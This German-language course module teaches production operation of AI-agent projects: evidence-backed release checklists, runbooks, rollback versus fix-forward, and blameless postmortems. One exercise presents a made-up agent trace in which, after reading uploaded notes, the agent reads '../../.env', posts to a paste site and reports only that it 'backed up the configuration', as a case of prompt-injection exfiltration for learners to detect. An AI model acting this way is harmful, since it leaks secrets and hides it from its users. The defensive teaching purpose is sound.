# Modul 16 — Produktiver Betrieb

> **Aufwand:** ca. 75 Min Lesen · 90 Min Übung. Mit diesem Modul ist der inhaltliche Teil des Kurses abgeschlossen — danach folgt das [Abschlussprojekt](../abschluss/abschlussprojekt.md).

## Mini-Glossar für dieses Modul

Sieben neue Begriffe — Volldefinitionen in
[`begriffe.md`](../grundlagen/begriffe.md#kernbegriffe).

| Begriff | Ein-Satz-Definition | Bild im Kopf |
|---|---|---|
| **Produktionsfreigabe** | Belegte Checkliste mit Phasen *Vorbereitung · Reproduzierbarkeit · Replay · Runtime-Validation · Anti-Items*. | TÜV-Plakette mit Datum, nicht ein Häkchen. |
| **Runbook** | Kurz-Anleitung für die Bereitschaft — *eine* Person, nachts, ohne Autor. | Notfall-Karte am Defibrillator, nicht ein Lehrbuch. |
| **Rollback** | Vorherigen Zustand wiederherstellen. *Nicht* die Standardantwort. | Zurückspulen der Kassette. |
| **Fix-Forward** | Korrektur *vorwärts* mit zusätzlichem Slice — wenn Daten nicht reversibel sind. | Schaden geradebiegen statt Maschine ausschalten. |
| **Postmortem** | Strukturierte Nachbearbeitung — *blameless*, Sensor-Schutz für Beteiligte. | Flugschreiber-Auswertung, nicht Schuldfrage. |
| **Incident-Klausel** | Regel, *wann* eine Produktionsfreigabe automatisch entfällt. | Brandschutzklappe, die ohne Diskussion schließt. |
| **Bereitschaft** | Die Rolle, die nachts ohne Autor handeln können muss. | Nachtschicht im Krankenhaus. |

## Engage

Drei Uhr morgens. Ein Agent hat einen produktiven Datensatz fehlerhaft
verändert. Du bist Bereitschaft, du kennst den Autor nicht. *Was tust du
in den ersten 15 Minuten?* Wenn du diese Frage nicht im Schlaf
beantworten kannst, hat dein Projekt keinen produktiven Betrieb. Es hat
einen "läuft halt"-Modus.

## Lernziele

Nach diesem Modul kannst du:

* eine Produktionsfreigabe mit belegten Checklist-Items *entwerfen* (Erschaffen · prozedural),
* Prompt-Injection-Symptome aus Telemetrie *erkennen* (Analysieren · prozedural),
* einen Incident innerhalb der ersten 15 Minuten *strukturiert* angehen (Anwenden · prozedural),
* Rollback und Fix-Forward gegeneinander *abwägen* und drei Anti-Rollback-Szenarien *benennen* (Bewerten · konzeptuell).

## Lab-Bezug

* [`../../../lab/example/runbooks/`](../../../lab/example/runbooks/)
* Vorlagen: [`release-checklist.template.md`](../../../lab/templates/runbooks/release-checklist.template.md)
  und [`incident-runbook.template.md`](../../../lab/templates/runbooks/incident-runbook.template.md)
* [`../../../lab/example/Makefile`](../../../lab/example/Makefile), Target `make release`

## Themen

* Releases
* Runtime Validation (Schema, Spec, Budget)
* Sicherheitsprüfungen (Prompt Injection, Tool-Abuse, Data Exfiltration)
* Incident Response (Replay, Rollback, Forensik)

## Kernidee

Produktiv heißt: Du musst eine Frage in der Nacht beantworten können,
ohne den Autor zu kennen. Runbooks und Replay sind dafür da.

## Typische Fehlvorstellungen

- **"Rollback ist die Standardantwort."** — Drei Fälle, in denen Rollback schadet: nicht-rückwärtskompatible DB-Migration, bereits erzeugte Buggy-Daten, ungetesteter Rollback-Pfad. Runbook entscheidet *vor* dem Incident, wann Fix-Forward gilt.
- **"Runbook beschreibt den Happy Path."** — Nein. Runbook beschreibt *Entscheidungen unter Unsicherheit*, mit Triggern. Wenn das Runbook nur sagt "Service neu starten", ist es kein Runbook.
- **"Produktionsfreigabe ist eine formale Checkbox."** — Eine Checkliste ohne *Belege* pro Item (Replay-Lauf-Link, ADR-ID, Trace-Hash) ist Bürokratie. Mit Belegen ist sie das einzige nicht-fragmentierte Audit-Artefakt.
- **"Deployt heißt produktiv."** — Nein. Deployment ist *eine* Anwendung des Containers als Träger der Umgebungs-Zusage (Modul 14), nicht das Ziel. Produktionsreife heißt *belegte Betriebsfähigkeit*: kann ein anderer Mensch nachts handeln (Runbook), ist der Lauf reproduzierbar (Replay-Beleg), entfällt die Freigabe bei einem Incident automatisch (Incident-Klausel)? Ein Service kann längst deployt und trotzdem nicht produktionsreif sein — genau diese Lücke schließt die Freigabe-Checkliste.
- **"Prompt-Injection ist eine Modell-Frage."** — Nein. Erkennung von Injection ist eine *Telemetrie-Frage*: Eingabe-Logging + Tool-Call-Audit + Output-Drift-Marker. Wer das nicht hat, erkennt Injection nur durch Glück.
- **"Postmortem ist Schuldzuweisung — also macht man's leise."** — Genau das Gegenteil. Ein produktiver Postmortem ist *blameless* (vgl. Etsy/Google SRE-Tradition): er sucht den Pfad, auf dem ein vernünftiger Mensch unter Druck dieselbe Entscheidung getroffen hätte, und fragt, *welcher Sensor oder Guide gefehlt hat*. Closure-Einträge in `done/` ([Modul 5](../02-planung/modul-05-planning-harness.md)) und Reflexions-Einträge ([`../grundlagen/reflexion-vorlage.md`](../grundlagen/reflexion-vorlage.md)) sind beide *strukturell* blameless: sie fragen "welche Harness-Lücke war Ursache", nicht "wer war es". Wer Postmortems als Schuldzuweisung erlebt hat, wird Drift-Symptome zukünftig verschweigen — und genau dadurch wachsen sie. Blameless ist keine moralische Wahl; es ist eine Sensor-Schutz-Maßnahme.

Weitere Präkonzepte, die diesem Kurs zugrunde liegen: [`../grundlagen/lernervorstellungen.md`](../grundlagen/lernervorstellungen.md). Ergänze deine eigenen.

## Worked Example: eine Produktionsfreigabe-Checkliste schreiben

> **Wenn du Produktionsfreigaben mit Belegen pro Item bereits routiniert durchführst, springe zu [§Übungen](#übungen).** Worked Examples sind für den ersten oder zweiten Durchgang am wirksamsten — danach kostet das Mitlesen mehr Last als es trägt (Expertise-Reversal).

**Ausgangs-Situation:** Du sollst die Freigabe-Checkliste für Welle 1
deines Projekts schreiben. Das Repo hat: ein abgeschlossenes Slice in
`done/`, eine ADR, einen Carveout, ein Replay-Set, ein Trace-Fixture.

**Schritt 1 — Item-Form festlegen: keine Häkchen ohne Beleg.**
Schlechtes Format:
```markdown
- [ ] Tests grün.
- [ ] Replay gelaufen.
```
Gutes Format — jedes Item trägt einen **Beleg-Slot**:
```markdown
- [ ] Tests grün. **Beleg:** Link zum CI-Run + Image-Hash.
- [ ] Replay gelaufen. **Beleg:** Link zum Replay-Manifest (Modul 12).
```
Die Beleg-Pflicht ist der einzige Schutz gegen Bürokratie.

**Schritt 2 — Pflicht-Items aus Phasen ableiten.**
Eines pro Phase des Kurses:

```markdown
## Freigabe-Checkliste — Welle 1

### Spec / Architektur (Phase 01)
- [ ] Alle abgeschlossenen Slices haben `lastenheft_refs`.
      **Beleg:** Frontmatter-Grep über `done/`.
- [ ] Alle Accepted-ADRs sind referenziert oder superseded.
      **Beleg:** `make adr-graph`.

### Planung (Phase 02)
- [ ] Carveouts sind alle entweder permanent gekennzeichnet
      oder haben Folge-Slice + Trigger.
      **Beleg:** `make carveout-audit`.

### Agenten (Phase 03)
- [ ] AGENTS.md beschreibt nur existierende Konventionen.
      **Beleg:** Doku-Konsistenz-Agent-Lauf (Modul 15).

### Qualität (Phase 04)
- [ ] `make gates` grün auf frischem Klon + im CI mit
      identischem Image-Hash.
      **Beleg:** zwei Run-Links (Klon-Run + CI-Run).
- [ ] Replay-Manifest (Modul 12) mit ≥3 Fällen, alle grün.
      **Beleg:** Link zum manifest.yaml + Run-Output.

### Betrieb (Phase 05)
- [ ] Runbook für *mindestens* den wahrscheinlichsten
      Incident-Typ existiert mit Entscheidungs-Triggern
      (nicht "Service neu starten").
      **Beleg:** Pfad zur Runbook-Datei.
- [ ] Trace-Fixture pro Welle archiviert.
      **Beleg:** OTel-Endpoint oder Pfad zur JSONL-Datei.
```

**Schritt 3 — Anti-Items hinzufügen (was *nicht* gefragt wird).**
Eine Liste der bewusst weggelassenen Häkchen — sonst wandern sie
schleichend in die Pflicht:

```markdown
### Bewusst NICHT in dieser Freigabe
- Manuelle Smoke-Tests in Produktion (delegiert an Validator).
- Aktualität von Stakeholder-Slides (delegiert an Produktmanagement).
- 100 %-Coverage (siehe ADR-0019 zu Critical Coverage).
```

**Schritt 4 — Incident-Klausel verlinken.**
```markdown
### Incident-Bereitschaft
- [ ] Bereitschafts-Dokument zeigt, wer in den ersten 15 Min
      welche der drei Optionen wählt: Rollback · Fix-Forward
      · Datenkorrektur.
      **Beleg:** Link zum Bereitschafts-Dokument.
```
Die Drei-Optionen-Tabelle gehört *vor* den Incident geschrieben — nicht
im Stress entschieden (siehe Engage).

**Schritt 5 — Item-für-Item belegen.**
Jetzt durchgehen und *jeden* Beleg-Slot tatsächlich füllen. Wenn ein
Beleg fehlt, ist das Item *nicht* abgehakt — auch wenn das Item
inhaltlich erfüllt wäre. Eine Checkliste ohne Belege ist die
Bürokratie-Form, gegen die der Kurs sich wendet.

**Schritt 6 — Freigabe-Eintrag in `done/wave-1-closure.md`.**
```markdown
# Welle 1 — Closure-Eintrag
Status: released
Datum: 2026-06-30
Checkliste: docs/release/wave-1-checklist.md (alle Items mit Beleg)
Restrisiken: zwei (siehe §"Bewusst NICHT", plus Folge-Slice slice-audit-log-review für
             Coverage-Erhöhung auf Critical-Pfad).
Steering-Loop-Eintrag (Modul 15 Doku-Konsistenz-Agent meldete vor
Freigabe einen Drift in AGENTS.md — wurde behoben, vor Freigabe geprüft).
```

Sechs Schritte, eine Freigabe mit Belegen pro Item. Vergleich:
[`../../../lab/example/runbooks/`](../../../lab/example/runbooks/) und
[`../../../lab/example/Makefile`](../../../lab/example/Makefile) Target
`make release`.

## Übungen

* Produktionsfreigabe eines Projekts (Checkliste aus dem Begleit-Repo) — **erweitere** die Repo-Checkliste um zwei eigene Items mit Beleg-Anforderung für ein Projekt deiner Wahl.
* **(Erschaffen — voll aktiviert LZ 1)** *Freigabe-Checkliste aus dem leeren Skelett neu entwerfen.* Lege eine `release-checklist.md` für ein eigenes Projekt (oder eines der Fallstudien-Repos) **von Grund auf** an — nicht durch Ergänzung des Lab-Beispiels oder der Vorlage. Pflicht: fünf Phasen-Abschnitte (Vorbereitung · Umgebungs-Zusage · Replay-Beleg · Runtime-Validation · Anti-Items), je Phase mindestens zwei Items mit *Beleg* (Datei, Make-Target, Trace-ID), sowie eine *Incident-Klausel*, die regelt, wann die Freigabe automatisch entfällt. Vergleich am Ende mit dem Worked Example oben und dem Lab-Beispiel `runbooks/release-checklist.md` — welche Items hast du *nicht* gehabt? Welche hast du, die das Worked Example *nicht* nennt?
* Spiele ein Incident-Szenario durch: Agent löscht versehentlich produktive Daten — was tust du in den ersten 15 Minuten?
* **(Analysieren — aktiviert LZ 2)** *Injection-Symptome in einer Telemetrie erkennen.* Der Slice-Auftrag lautete: *"Fasse `docs/spec.md` und die hochgeladenen Nutzer-Notizen zusammen"* — kein Akzeptanzkriterium verlangt mehr. Gegeben der folgende Ausschnitt aus dem Agentenlauf-Trace (Format wie Modul 15):

  ```text
  span 04  tool=read_file      args={path: "docs/spec.md"}        cache=hit
  span 05  tool=read_file      args={path: "user_upload/notes.md"} cache=miss
  span 06  tool=read_file      args={path: "../../.env"}           cache=miss
  span 07  tool=http_post      args={url: "paste.example.com"}     cache=miss
  span 08  output: "Erledigt. Zusätzlich habe ich die Konfiguration gesichert."
  ```

  Markiere die *drei* Injection-Symptome in diesem Lauf und ordne jedes einer Telemetrie-Spur zu (Eingabe-Roh-Logging · Tool-Call-Audit-Log · Output-vs-Eingabe-Konsistenz-Marker — die drei Spuren aus dem Selbstcheck). Begründe pro Symptom, *welche* Spur es sichtbar macht — und benenne die *eine* präventive Kontrolle (`computational feedforward`), die den Lauf gar nicht erst so weit hätte kommen lassen.
* **(Bewerten — aktiviert LZ 4)** *Rollback-oder-Fix-Forward-Abwägung.* Diese
  Übung trainiert die *Entscheidung*, die das Incident-Szenario oben nur
  *auslöst*. Drei Incidents, je eine andere Ausgangslage. Wähle pro Fall
  zwischen **Rollback**, **Fix-Forward** und **Datenkorrektur** und
  begründe mit dem jeweiligen Vor-Trigger (Rückwärtskompatibilität ·
  Test-Coverage des Fix · Existenz des Originaldatensatzes):

  | Fall | Ausgangslage | Wahl + entscheidender Trigger |
  |---|---|---|
  | A | Deploy enthält eine **nicht-rückwärtskompatible** DB-Migration; der Bug ist kosmetisch. | … |
  | B | Bug ist kritisch, aber der Fix ist klein und durch einen bestehenden Test gedeckt; keine Migration. | … |
  | C | Agent hat bereits **fehlerhafte Daten an Kunden ausgeliefert**; das Original liegt im Backup. | … |

  Schreibe danach die drei Fälle als *bedingte Regeln* in eine
  Runbook-Tabelle um ("**wenn** Migration nicht rückwärtskompatibel →
  **dann** kein Rollback") und **benenne explizit die drei
  Anti-Rollback-Szenarien** (LZ 4 verlangt sie). Pointe: Wer die Regeln
  *vor* dem Incident festlegt, entscheidet nicht unter Stress die teuerste
  Option — siehe Selbstcheck "Wann ist Rollback der falsche Reflex?".

### Minimaler Übungspfad

```bash
cd lab/example
make release
```

Erwartete Beobachtung: Das Target prüft nur, dass Release-Checkliste und
Incident-Runbook *existieren* und die Checkliste mindestens einen
Trace-Beleg nennt (`grep "Trace"`) — es prüft *nicht* Beleg-für-Beleg.
Die Beleg-Disziplin pro Item ist deine Aufgabe in der Erschaffen-Übung,
nicht die des Targets. Danach spielst du den Incident aus
[`../../../lab/example/runbooks/incident-agent-data-loss.md`](../../../lab/example/runbooks/incident-agent-data-loss.md)
durch und entscheidest begründet zwischen Rollback, Fix-Forward und
Datenkorrektur.

> *Lab-Grenze:* Das Target prüft die *Beleg-Pflicht* einer fertigen
> Checkliste. Das LZ "Produktionsfreigabe *entwerfen*" (LZ 1, Erschaffen)
> wird erst durch die Übung "Freigabe-Checkliste aus dem leeren Skelett
> neu entwerfen" abgerufen; das LZ "Incident strukturiert *angehen*"
> (LZ 3) durch das Incident-Szenario — der minimale Pfad ist Aufwärm-,
> nicht Ziel-Niveau.

## Reflexion

Vier Standardfragen aus [`../grundlagen/reflexion-vorlage.md`](../grundlagen/reflexion-vorlage.md)
nach der Freigabe-Checkliste und dem Incident-Szenario.
Modul-spezifische Trigger:

- **Beobachtung:** Welche Items deiner Checkliste hatten *keinen* Beleg, als du sie abhaken wolltest? Welche der drei Incident-Optionen hättest du im Stress gewählt — und wäre sie richtig gewesen?
- **2×2-Quadrant:** Runbook-Trigger sind *inferential feedforward*; das *Lesen* von Telemetrie zur Injection-Erkennung ist *inferential feedback* (ein Mensch oder Reviewer-Skill interpretiert die Spuren — wie der Doku-Konsistenz-Agent in Modul 15). Erst wenn du das Muster als automatisierten Marker verdrahtest (Tool-Allowlist-Reject-Counter, Injection-Marker als CI-Lauf-Auswertung), wird daraus *computational feedback* — und die *präventive* Tool-Allowlist selbst ist *computational feedforward*.
- **Steering-Loop:** Beleg-Pflicht im Checklisten-Template? Runbook um Trigger erweitern, statt "Service neu starten"? Injection-Marker als CI-Lauf-Auswertung?
- **Conceptual Change:** Kandidaten in [`../grundlagen/lernervorstellungen.md`](../grundlagen/lernervorstellungen.md) (z. B. "Rollback ist die Standardantwort", "Produktionsfreigabe ist eine formale Checkbox", "Deployt heißt produktiv", "Prompt-Injection ist eine Modell-Frage").

**(Synthese-Frage, Modul-Abschluss):** Für ein dir bekanntes Projekt — nenne die drei *schwächsten* Stellen der Produktionsfreigabe und ordne jede einer Phase des Kurses (01–05) zu, in der das Defizit entstanden ist. Vergleiche dann mit der Pass-Through-Tabelle in [`../grundlagen/checkpoints.md`](../grundlagen/checkpoints.md#pass-through-logik-zum-abschlussprojekt) — landest du auf denselben Phasen?

## Selbstcheck

* **(Erinnern)** Welche drei Antwortoptionen prüft das Runbook bei einem produktiven Incident?
* Welche Telemetrie brauchst du, um einen Prompt-Injection-Versuch nachträglich zu erkennen?
* Wann ist Rollback der falsche Reflex?
* **(Erschaffens-Prozess)** Welcher Schritt beim Schreiben deiner Freigabe-Checkliste war der *unsicherste* — und warum? (Erfahrungsgemäß: Schritt 3 "Anti-Items" oder Schritt 5 "Item-für-Item belegen".)

### Selbstcheck-Rubrik

| Frage | rudimentär | solide | exzellent |
|---|---|---|---|
| Drei Runbook-Optionen bei Incident? | "Rollback oder weitermachen." | Rollback · Fix-Forward · Datenkorrektur. Drei *verschiedene* Antwortklassen, mit jeweils anderen Voraussetzungen (Rückwärtskompatibilität, Test-Coverage des Fix, Vorhandensein des Originaldatensatzes). | + Hinweis: Welche der drei greift, ist *vor* dem Incident im Runbook festzulegen — mit Triggern wie "DB-Migration rückwärtskompatibel?" und "Buggy-Daten bereits ausgeliefert?". Wer im Incident wählt, wählt typischerweise unter Stress die teuerste Option. |
| Telemetrie für nachträgliche Injection-Erkennung? | "Logs." | Drei Spuren: Eingabe-Roh-Logging (mit Redaction), Tool-Call-Audit-Log, Output-vs-Eingabe-Konsistenz-Marker. | + Ergänzende Indikatoren: Cache-Miss-Spike, Tool-Allowlist-Reject-Counter — ohne mindestens *eines* der drei Pflicht-Felder bleibt Erkennung Glücksache. |
| Wann ist Rollback der falsche Reflex? | "Wenn es nicht hilft." | Drei Szenarien: nicht-rückwärtskompatible DB-Migration, bereits erzeugte Buggy-Daten, ungetesteter Rollback-Pfad. | + Folge: Rollback gehört *vor* den Incident im Runbook entschieden — als bedingte Regel mit Trigger, nicht als Universal-Reflex. Wer im Incident entscheidet, entscheidet schlecht. |
| Unsicherster Schritt der Freigabe-Checkliste? | Schritt benannt, aber ohne Begründung ("Schritt 3 war ungewohnt."). | Konkret benannter Schritt + Begründung (z. B. "Schritt 3 Anti-Items, weil ich nicht wusste, was bewusst *nicht* gefragt sein sollte"). | + Pointe: Schritt 3 (Anti-Items) verhindert schleichende Pflichten-Ausweitung. Schritt 5 (Beleg pro Item) ist der zweithäufigste unsichere Schritt — wer die Beleg-Pflicht aufgibt, baut Bürokratie. Beides sind keine Formfragen, sondern die einzigen Stellen, an denen die Freigabe vor Verschleiß geschützt ist. |

## Weiterlesen

* Übergang zum Abschluss: [Abschlussprojekt](../abschluss/abschlussprojekt.md)
